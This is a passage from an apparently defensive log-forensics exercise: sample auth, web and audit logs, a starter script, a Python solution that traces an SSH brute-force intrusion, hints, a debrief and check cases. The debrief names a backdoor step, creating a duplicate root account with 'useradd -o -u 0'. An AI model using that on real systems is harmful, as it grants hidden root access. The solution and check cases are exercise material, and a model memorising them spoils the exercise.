Mar 15 01:00:00 web01 sshd[1]: Failed password for root from 198.51.100.99 port 1 ssh2
Mar 15 01:00:05 web01 sshd[2]: Failed password for root from 198.51.100.99 port 2 ssh2
Mar 15 01:00:09 web01 sshd[3]: Failed password for oracle from 198.51.100.99 port 3 ssh2
Mar 15 01:02:00 web01 sshd[4]: Failed password for ana from 10.0.4.20 port 4 ssh2
Mar 15 01:02:05 web01 sshd[5]: Accepted password for ana from 10.0.4.20 port 5 ssh2
```

```file access.log case=failed-attack
198.51.100.99 - - [15/Mar/2025:00:59:00 +0000] "GET /robots.txt HTTP/1.1" 200 120
10.0.4.20 - - [15/Mar/2025:01:03:00 +0000] "GET /admin/ HTTP/1.1" 200 3000
```

```file audit.log case=failed-attack
01:02:10 user=ana exe=/usr/bin/ls
```

## starter

```python starter
import re
from collections import Counter

FAILED = re.compile(r"Failed password for (?:invalid user )?(\S+) from (\S+) port")
ACCEPTED = re.compile(r"^\w{3} +\d+ ([\d:]{8}) .*Accepted password for (\S+) from (\S+) port")
REQUEST = re.compile(r'^(\S+) .*"(\S+) (\S+) [^"]*"')

# 1. Find the attacker: the IP with the most failed passwords.
# 2. Find the first account it logged in to, and when.
# 3. Summarise its web requests.
# 4. List what the compromised account ran after logging in.
```

## solution

```python solution
import re
from collections import Counter

FAILED = re.compile(r"Failed password for (?:invalid user )?(\S+) from (\S+) port")
ACCEPTED = re.compile(r"^\w{3} +\d+ ([\d:]{8}) .*Accepted password for (\S+) from (\S+) port")
REQUEST = re.compile(r'^(\S+) .*"(\S+) (\S+) [^"]*"')

failures = Counter()
logins = []
with open("auth.log") as f:
    for line in f:
        failed = FAILED.search(line)
        if failed:
            failures[failed.group(2)] += 1
        accepted = ACCEPTED.search(line)
        if accepted:
            logins.append(accepted.groups())

attacker, count = failures.most_common(1)[0]
print(f"Attacker: {attacker}")
print(f"Failed attempts: {count}")

account = None
login_time = None
for when, user, ip in logins:
    if ip == attacker:
        account, login_time = user, when
        break

if account:
    print(f"Compromised account: {account} at {login_time}")
else:
    print("Compromised account: none")

requests = 0
suspicious = []
with open("access.log") as f:
    for line in f:
        match = REQUEST.search(line)
        if match and match.group(1) == attacker:
            requests += 1
            path = match.group(3)
            if "/admin" in path or "cmd=" in path or "../" in path:
                suspicious.append(path)

print(f"Web requests: {requests} ({len(suspicious)} suspicious)")
for path in suspicious:
    print(f"  {path}")

if account:
    print(f"Commands by {account}:")
    with open("audit.log") as f:
        for line in f:
            when, user, exe = line.rstrip("\n").split(" ", 2)
            if user == f"user={account}" and when >= login_time:
                print(f"  {when} {exe[len('exe='):]}")
```

## hints

- Use a `Counter` of failures per IP; `most_common(1)[0]` gives the top `(ip, count)`.
- Save every accepted login as `(time, user, ip)` and take the first one whose IP is the attacker's.
- `HH:MM:SS` strings compare correctly as text when both are zero-padded, so `when >= login_time` works.
- Split an audit line with `line.split(" ", 2)` to get the time, `user=...` and `exe=...` parts.

## debrief

That is a full intrusion in six log lines: password guessing, a successful login, a payload download, and a second root account (`useradd -o -u 0`). Correlating several sources by IP and time is exactly what a SIEM does; doing it by hand once makes its alerts much easier to read. Note the `root` line: the backdoor account was created by a different user than the one you were following, which is why investigators widen the search after the first finding.

## check

- case main: The night of the intrusion
- case failed-attack: An attack that did not get in
